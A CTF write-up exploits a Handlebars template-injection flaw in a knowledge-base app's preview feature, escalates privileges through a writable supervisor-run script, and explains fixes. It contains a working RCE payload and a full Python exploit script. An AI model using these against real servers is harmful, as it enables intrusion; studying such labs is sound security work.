---
title: "Hack The Holidays CTF 2026: Scribe (Web, SSTI Handlebars)"
description: "A template engine advertised as harmless, taken all the way to code execution and privilege escalation."
date: 2026-12-28 22:00:00 +0000
categories: [Writeups, Hack The Holidays CTF 2026]
hidden: true
tags: [ctf, hacktheholidays, web, ssti, rce, handlebars, privilege-escalation]
---

## Challenge Summary

| Attribute | Details |
|:---|:---|
| **Event** | [Hack The Holidays CTF 2026](https://peshawarpentesters.org/) |
| **Category** | Web / Server-Side Template Injection (SSTI) |
| **Difficulty** | Hard (450 pts) |
| **Platform** | WebVerse Labs |
| **Flag** | `WEBVERSE{8018b8d6266d8b8e2faf9b811cbffa90}` |
| **Solved By** | **0xR3v3ng3r** |

---

### Server-Side Template Injection in Handlebars, then privilege escalation

**Overview.** Scribe is a knowledge-base (help-center) builder: you write articles, file them into collections, and preview the public rendering of the documentation. That kind of feature, previewing user-supplied content, is exactly what draws a pentester's eye, because "preview" often means "run my text through a server-side rendering engine".

**Reconnaissance.** The site exposes three areas: `/` (the article list, 7 articles and 4 collections), `/help` (the public help center) and `/docs`, a "Preview guide" page that describes the template engine itself.

![Preview guide](/assets/img/posts/hack-the-holidays-2026/scribe/fig1_docs.png){: .shadow .rounded-10 }

Two facts stand out. First, every article is a template: you can insert merge fields such as {% raw %}`{{customer.name}}`, `{{plan}}`, `{{product}}`{% endraw %}, which the server replaces at render time. Second, the page claims Scribe uses a "logicless template language ... there is nothing to evaluate, so rendering an article is never more dangerous than printing text." That is a security promise, and in a CTF a loud "it is safe, there is nothing to evaluate" is almost always an invitation to prove otherwise. The {% raw %}`{{ ... }}`{% endraw %} syntax is characteristic of the Mustache / Handlebars family.

Opening an article editor (`/articles/a1/edit`), the page JavaScript shows that the live preview button sends:

```js
fetch("/preview", {
  method: "POST",
  headers: { "Content-Type": "application/json" },
  body: JSON.stringify({ id: "a1", body: ta.value }),
});
```

That is our injection point: `POST /preview` with a JSON `{id, body}`, where `body` is rendered server-side.

**Identifying the engine.** Before exploiting we fingerprint the engine, because the payload depends on it. A trap expression returns a signed error:

![Fingerprint](/assets/img/posts/hack-the-holidays-2026/scribe/fig2_fingerprint.png){: .shadow .rounded-10 }

{% raw %}
```
Parse error on line 1:
X{{7*7}}X
---^
Expecting 'ID','STRING','NUMBER','BOOLEAN','UNDEFINED','NULL','DATA', got 'INVALID'
```
{% endraw %}

That error text is exactly the one produced by the **Handlebars.js** parser, the most common template engine on Node.js. So we have Handlebars running inside a Node.js process. Handlebars does present itself as "logicless", but that does not mean you cannot escape it: for years Handlebars has been known for an SSTI technique that reaches the JavaScript `Function` constructor, the equivalent of `eval()`.

**From template injection to JavaScript.** In JavaScript, arbitrary code execution from a string goes through the `Function` constructor: `Function("return ...")()` builds and runs a function. To get there from Handlebars you walk the prototype chain: `object.constructor` gives `Object`, then `Object.constructor` gives `Function`. Recent Handlebars versions block direct access to `constructor`, `__proto__` and `prototype` through a plain {% raw %}`{{this.constructor}}`{% endraw %}, so we test the `lookup` helper, which normally reads a property dynamically:

![lookup constructor](/assets/img/posts/hack-the-holidays-2026/scribe/fig3_lookup.png){: .shadow .rounded-10 }

{% raw %}
```
{{lookup this "constructor"}}  =>  function Object() { [native code] }
```
{% endraw %}

The `lookup` helper is not filtered: it hands us `Object`. Applying it twice, {% raw %}`lookup (lookup this "constructor") "constructor"`{% endraw %}, yields the `Function` constructor, our `eval()`.

A second obstacle: if we naively call {% raw %}`{{Fn "return 7"}}`{% endraw %}, Handlebars treats `Fn` as a helper and automatically appends an `options` object as the last argument, so we end up with `Function("return 7", options)`; Handlebars uses the last argument as the function body and `String(options)` is `"[object Object]"`, a syntax error. The classic workaround builds the argument array by hand and calls the constructor through `.apply`, the well-known Handlebars "push/pop/apply" payload:

{% raw %}
```handlebars
{{#with "s" as |string|}}{{#with "e"}}
  {{#with split as |conslist|}}
    {{this.pop}}
    {{this.push (lookup string.sub "constructor")}}   {{!-- conslist = [Function] --}}
    {{this.pop}}
    {{#with string.split as |codelist|}}
      {{this.pop}}
      {{this.push "MY_JS_CODE"}}                       {{!-- codelist = [code] --}}
      {{this.pop}}
      {{#each conslist}}
        {{#with (string.sub.apply 0 codelist)}}         {{!-- Function.apply(0,[code]) --}}
          {{this}}
        {{/with}}
      {{/each}}
    {{/with}}
  {{/with}}
{{/with}}{{/with}}
```
{% endraw %}

Using `return require('child_process').execSync('id').toString();` as the code returns `require is not defined`: `require` is not a global inside a `Function`. But `process` is, so we go through `process.mainModule.require('child_process')`:

![RCE](/assets/img/posts/hack-the-holidays-2026/scribe/fig4_rce.png){: .shadow .rounded-10 }

```
id  ->  uid=1101(scribe) gid=999(scribe) groups=999(scribe)
```

RCE confirmed: we run system commands in the container as `scribe`.

**The permission wall.** Listing the root shows the flag, but owned by `deploy` with `0600` permissions:

```
ls -la /
-rw------- 1 deploy deploy   43 flag.txt      <-- 0600, owner deploy
-rwxr-xr-x 1 root   root    519 entrypoint.sh
```

We are `scribe`, so `cat /flag.txt` returns Permission denied. We must escalate from `scribe` to `deploy`. Inspecting `/opt/scribe` and the supervisord configuration reveals the path:

![Privilege escalation vector](/assets/img/posts/hack-the-holidays-2026/scribe/fig5_privesc.png){: .shadow .rounded-10 }

```ini
[program:publisher]
command=/opt/scribe/publisher.sh
user=deploy                      ; runs as DEPLOY

[unix_http_server]
file=/var/run/supervisor.sock
chmod=0770
chown=root:scribe                ; socket reachable by group scribe
```

The escalation is elegant: `/opt/scribe/publisher.sh` is writable by `scribe` (us) but executed by the `publisher` program as `deploy`, and the supervisor control socket is `root:scribe` / `0770`, so the `scribe` group can drive supervisor and restart a program.

**Privilege escalation and flag capture.** The plan: rewrite `publisher.sh` to copy the flag to a world-readable location (`cp /flag.txt /tmp/scribeflag.txt ; chmod 644 /tmp/scribeflag.txt`), restart the `publisher` program through the supervisor socket (XML-RPC `supervisor.stopProcess` then `supervisor.startProcess`), let it run as `deploy`, read the flag, and copy it out.

![Reading the flag](/assets/img/posts/hack-the-holidays-2026/scribe/fig6_flag.png){: .shadow .rounded-10 }

```
cat /tmp/pubid.txt  ->  uid=1102(deploy) gid=1102(deploy) groups=1102(deploy)
```

**Flag:** `WEBVERSE{8018b8d6266d8b8e2faf9b811cbffa90}`

### Final exploit (A to Z)

The full script is in `exploit.py`. It chains fingerprint, Handlebars RCE primitive, rewriting `publisher.sh`, restart through the supervisor socket, and flag read.

```bash
python exploit.py https://<instance>.mystery-challenges.webverselabs-pro.com
```

{% raw %}
```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Exploit A-Z - Challenge "Scribe" (Hack The Holiday's 2026, HARD, 450 pts)
-------------------------------------------------------------------------
Chaine : SSTI Handlebars (preview d'article) -> RCE dans le process Node
         -> elevation de privilege (scribe -> deploy) via publisher.sh
         -> lecture de /flag.txt (0600 deploy).

Usage : python exploit.py https://<instance>.mystery-challenges.webverselabs-pro.com
"""
import sys, json, base64, requests

BASE = sys.argv[1].rstrip("/") if len(sys.argv) > 1 else "http://localhost:3000"
S = requests.Session()

def preview(body):
    """Rend un template d'article cote serveur et renvoie le HTML produit."""
    r = S.post(BASE + "/preview",
               headers={"Content-Type": "application/json"},
               data=json.dumps({"id": "a1", "body": body}), timeout=30)
    # on nettoie le HTML pour ne garder que le texte rendu
    t = r.text
    for a, b in [("&#x3D;", "="), ("&gt;", ">"), ("&lt;", "<"), ("&amp;", "&"),
                 ("&#39;", "'"), ("&quot;", '"'), ("&#x27;", "'")]:
        t = t.replace(a, b)
    import re
    t = re.sub(r"<[^>]+>", "", t)
    return t.strip()

# --- Primitive RCE : paye Handlebars qui atteint le constructeur Function ---
# L'astuce "split/apply" evite que Handlebars n'ajoute son objet 'options'
# comme argument du constructeur Function (ce qui casserait le corps).
def rce_js(js_code):
    code = "return eval(process.mainModule.require('buffer')" \
           ".Buffer.from('" + base64.b64encode(js_code.encode()).decode() + "','base64').toString());"
    code = code.replace("\\", "\\\\").replace('"', '\\"')
    payload = (
        '{{#with "s" as |string|}}{{#with "e"}}'
        '{{#with split as |conslist|}}'
        '{{this.pop}}{{this.push (lookup string.sub "constructor")}}{{this.pop}}'
        '{{#with string.split as |codelist|}}'
        '{{this.pop}}{{this.push "' + code + '"}}{{this.pop}}'
        '{{#each conslist}}{{#with (string.sub.apply 0 codelist)}}{{this}}{{/with}}{{/each}}'
        '{{/with}}{{/with}}{{/with}}{{/with}}'
    )
    return preview(payload)

def rce_cmd(cmd):
    js = ("try{return process.mainModule.require('child_process')"
          ".execSync(" + json.dumps(cmd) + ",{stdio:['pipe','pipe','pipe']}).toString();}"
          "catch(e){return 'ERR:'+e.message;}")
    return rce_js(js)

def main():
    # 1) Fingerprint : {{7*7}} declenche une "Parse error" typique de Handlebars
    print("[*] Fingerprint :", preview("X{{7*7}}X")[:80])

    # 2) Preuve RCE
    print("[*] id  :", rce_cmd("id").strip())
    print("[*] flag perms :", rce_cmd("ls -l /flag.txt").strip())

    # 3) Elevation : reecrire le worker 'publisher' (ecrivable, tourne en deploy)
    sh = ("#!/bin/sh\n"
          "cp /flag.txt /tmp/scribeflag.txt 2>/dev/null\n"
          "chmod 644 /tmp/scribeflag.txt 2>/dev/null\n"
          "while true; do sleep 20; done\n")
    writer = ("var fs=process.mainModule.require('fs');"
              "fs.writeFileSync('/opt/scribe/publisher.sh'," + json.dumps(sh) + ");"
              "return 'written';")
    print("[*] publisher.sh :", rce_js(writer))

    # 4) Redemarrer 'publisher' via la socket supervisor (accessible groupe scribe)
    restart = r"""var http=process.mainModule.require('http');
function rpc(m){return new Promise(function(res){
 var xml='<?xml version="1.0"?><methodCall><methodName>'+m+
   '</methodName><params><param><value><string>publisher</string></value></param></params></methodCall>';
 var req=http.request({socketPath:'/var/run/supervisor.sock',path:'/RPC2',method:'POST',
   headers:{'Content-Type':'text/xml','Content-Length':Buffer.byteLength(xml)}},
   function(r){var b='';r.on('data',d=>b+=d);r.on('end',()=>res(b));});
 req.on('error',e=>res('ERR'+e.message));req.write(xml);req.end();});}
(async()=>{await rpc('supervisor.stopProcess');await new Promise(r=>setTimeout(r,500));
 await rpc('supervisor.startProcess');})();return 'restarted';"""
    print("[*] restart :", rce_js(restart))

    # 5) Le flag a ete copie en 0644 par le process deploy -> on le lit
    import time; time.sleep(2)
    print("[*] pubid :", rce_cmd("cat /tmp/pubid.txt 2>/dev/null").strip())
    flag = rce_cmd("cat /tmp/scribeflag.txt").strip()
    print("\n[+] FLAG :", flag)

if __name__ == "__main__":
    main()
```
{% endraw %}

### Analysis

**The attack path, end to end.** An article-preview feature sends the user's text into a server-side Handlebars engine; an SSTI reaches the JavaScript `Function` constructor and gives code execution inside the Node process; that RCE, as the low-privileged `scribe` user, cannot read the flag (0600 deploy), but it can rewrite `publisher.sh`, a script owned by `scribe` yet executed by `deploy`, and restart it through the supervisor socket reachable by group `scribe`; the worker then runs as `deploy`, copies the flag out in clear, and we read it. A harmless-looking text field became a full compromise in two hops: RCE, then privesc.

**The logic behind the challenge.** The core issue is SSTI (CWE-1336 / CWE-94). The pedagogical trap is the "logicless template language ... nothing to evaluate" claim: it is true on paper (Handlebars does not evaluate `7*7`) but false in practice, because the engine lives in a JavaScript runtime where every object exposes, through its prototype chain, the `Function` constructor, hence an `eval`. The `constructor` filter added by Handlebars is bypassed by the `lookup` helper, and the injected `options` argument is bypassed by building the argument array by hand and calling `.apply`. The second half of the challenge shows defense in depth done badly: the flag was isolated in a separate account (`deploy`) and the app runs under a restricted account (`scribe`), but a script owned by `scribe` is executed by `deploy`, and the supervisor admin socket is open to the application group. Those two small misconfigurations turn a mere application account into a bridge to the privileged one.

**How to fix it.** The priority is the SSTI: never render a Handlebars template whose body comes from the user. Let users supply only data and keep the template server-side, or use whitelisted merge fields (plain string replacement of {% raw %}`{{customer.name}}`{% endraw %} with values, never `Handlebars.compile` on attacker text). Failing that, run the rendering in a real JavaScript sandbox (a properly configured `isolated-vm`, with no access to `process`/`require`). As defense in depth, fix the privesc chain: a script executed by `deploy` must never be writable by `scribe` (own `publisher.sh` as `deploy`/`root`, `0755`), and the supervisor control socket must not be reachable by the application group (`chown root:root`, `chmod 0700`), so a `scribe` RCE can neither rewrite the worker nor restart it. Finally, a secret should not rely on file permissions alone: injecting the flag as an environment variable of an isolated service, unreachable from the application process, would have broken the chain.

---

*Challenge solved by **0xR3v3ng3r***
